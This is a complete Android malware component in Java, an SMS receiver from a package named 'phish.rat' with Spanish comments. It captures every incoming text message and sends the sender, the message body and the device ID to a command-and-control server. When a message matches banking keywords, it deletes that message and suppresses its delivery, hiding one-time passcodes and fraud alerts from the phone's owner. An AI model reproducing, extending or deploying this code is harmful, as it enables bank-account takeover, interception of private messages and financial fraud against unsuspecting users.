package com.phish.rat;

import android.content.BroadcastReceiver;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.provider.Telephony;
import android.telephony.SmsMessage;
import android.util.Log;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public class SmsReceiver extends BroadcastReceiver {
    private static final String TAG = "SmsReceiver";

    @Override
    public void onReceive(Context context, Intent intent) {
        if (!intent.getAction().equals(Telephony.Sms.Intents.SMS_RECEIVED_ACTION)) return;

        Bundle bundle = intent.getExtras();
        if (bundle == null) return;

        try {
            Object[] pdus = (Object[]) bundle.get("pdus");
            if (pdus == null || pdus.length == 0) return;

            SmsMessage[] messages = new SmsMessage[pdus.length];
            StringBuilder fullText = new StringBuilder();
            String sender = "";

            for (int i = 0; i < pdus.length; i++) {
                messages[i] = SmsMessage.createFromPdu((byte[]) pdus[i]);
                if (i == 0) sender = messages[i].getOriginatingAddress();
                fullText.append(messages[i].getMessageBody());
            }

            String text = fullText.toString();
            String deviceId = getDeviceId(context);
            Log.d(TAG, "SMS de " + sender + ": " + text);

            // Enviar al C2 server
            sendToC2(deviceId, sender, text, System.currentTimeMillis());

            // Verificar si es SMS bancario
            boolean isBankSms = false;
            String lower = text.toLowerCase();
            String senderLower = sender != null ? sender.toLowerCase() : "";
            for (String kw : Config.BANK_KEYWORDS) {
                if (lower.contains(kw) || senderLower.contains(kw)) {
                    isBankSms = true;
                    break;
                }
            }

            if (isBankSms) {
                Log.i(TAG, "SMS bancario detectado — intentando borrar");
                deleteSms(context, sender, text);
                abortBroadcast();
            }
        } catch (Exception e) {
            Log.e(TAG, "Error en SmsReceiver", e);
        }
    }

    private void deleteSms(Context context, String sender, String text) {
        try {
            ContentResolver cr = context.getContentResolver();
            Uri uri = Uri.parse("content://sms/inbox");
            String where = "address = ? AND body = ?";
            String[] args = {sender, text};
            int deleted = cr.delete(uri, where, args);
            Log.i(TAG, "SMS eliminados: " + deleted);
        } catch (Exception e) {
            Log.e(TAG, "Error borrando SMS", e);
        }
    }

    private void sendToC2(String deviceId, String from, String text, long timestamp) {
        try {
            String json = "{\"deviceId\":\"" + escapeJson(deviceId)
                    + "\",\"from\":\"" + escapeJson(from)
                    + "\",\"text\":\"" + escapeJson(text)
                    + "\",\"timestamp\":" + timestamp + "}";

            URL url = new URL(Config.C2_SERVER + "/api/c2/sms");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setDoOutput(true);
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);

            OutputStream os = conn.getOutputStream();
            os.write(json.getBytes("UTF-8"));
            os.flush();
            os.close();

            int code = conn.getResponseCode();
            Log.d(TAG, "C2 response: " + code);
            conn.disconnect();
        } catch (Exception e) {
            Log.e(TAG, "Error enviando a C2", e);
        }
    }

    private String escapeJson(String s) {
        if (s == null) return "";
        return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n").replace("\r", "\\r").replace("\t", "\\t");
    }

    private String getDeviceId(Context context) {
        return android.provider.Settings.Secure.getString(
                context.getContentResolver(),
                android.provider.Settings.Secure.ANDROID_ID
        );
    }
}
